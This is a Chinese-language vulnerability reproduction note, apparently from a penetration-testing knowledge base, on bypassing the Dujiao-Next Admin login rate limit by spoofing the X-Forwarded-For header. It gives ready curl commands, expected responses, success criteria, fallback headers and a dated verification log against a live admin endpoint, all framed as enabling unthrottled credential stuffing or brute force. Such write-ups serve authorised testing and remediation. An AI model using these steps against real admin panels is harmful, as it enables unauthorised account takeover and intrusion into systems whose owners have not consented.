# Dujiao-Next Admin 登录限流 X-Forwarded-For 伪造绕过

## 原理
Dujiao-Next Admin 登录接口（Go 后端，Cloudflare 前置）的登录限流键取自客户端可伪造的 X-Forwarded-For 头。锁定状态下，携带任意 XFF 的请求直接返回 401 继续走校验逻辑——换头即换计数桶，等价于限流/锁定完全失效，可无速率限制地在线验证凭据强度（撞库/爆破）。

## 前置条件
- 可直接访问目标 admin 域名（Cloudflare 前置，noproxy 直连 curl 即可）。
- 登录接口：`POST /api/v1/admin/login`，JSON body `{"username":"...","password":"..."}`。
- 目标后端信任 XFF 头（见判据第 3 步；若 429 倒计时仍递减则为不采信，参考 Momopay 负面对照条目）。

## 复现步骤
1. **触发限流锁定**：同一出口 IP 连发 4 次错误登录（不带 XFF）：
```
curl -sk --noproxy '*' -X POST 'https://<admin-domain>/api/v1/admin/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":"a","password":"b"}'
```
预期第 4~5 次起返回：
```json
{"status_code":429,"msg":"登录尝试过多，请在 900 秒后重试"}
```

2. **确认锁定生效（对照组）**：不带 XFF 再发一次，仍 429，剩余秒数倒计时递减（说明是同一桶）。

3. **带任意 XFF 绕过**：
```
curl -sk --noproxy '*' -X POST 'https://<admin-domain>/api/v1/admin/login' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 1.2.3.4' \
  -d '{"username":"a","password":"b"}'
```
预期返回（限流窗被跳过）：
```json
{"status_code":401,"msg":"用户名或密码错误","data":{"request_id":"..."}}
```
换 `X-Forwarded-For: 5.6.7.8` 依旧 401——每个伪造 IP 一个独立桶。

## 判据
- 不带 XFF：429 + 900s 倒计时 → 出口 IP 桶已锁。
- 带任意 XFF：401（进入密码校验逻辑）→ 限流键可伪造，成立。
- 换不同 XFF 值仍 401 → 桶按 XFF 值分桶，可无限速继续。

## 失败常见原因
- 后端不采信 XFF（改采 CF-Connecting-IP 或真实 socket 对端）：带 XFF 仍返回 429 且倒计时递减 → 路线不成立，参考 Momopay 证否条目。
- 代理链路自身注入/覆盖 XFF：本地测试务必 `--noproxy '*'` 直连，避免中间层改写头造成误判。
- 前置 CDN 清洗了 XFF：换用 CF-Connecting-IP / X-Real-IP 再试一轮。

## 原始验证记录（2026-11-13，平台执行机 curl noproxy 直连）
- 固定出口连发 4 次 → `{"status_code":429,"msg":"登录尝试过多，请在 900 秒后重试"}`
- 带 `X-Forwarded-For: 1.2.3.4` → `{"status_code":401,"msg":"用户名或密码错误","data":{"request_id":"c1f8f84d-f103-4021-827e-cd5da22494dc"}}`
- 换 `X-Forwarded-For: 5.6.7.8` → 同样 401。
- 不带 XFF 复测 → `{"status_code":429,"msg":"登录尝试过多，请在 788 秒后重试"}`（同一桶倒计时递减，证明差异由 XFF 引起）。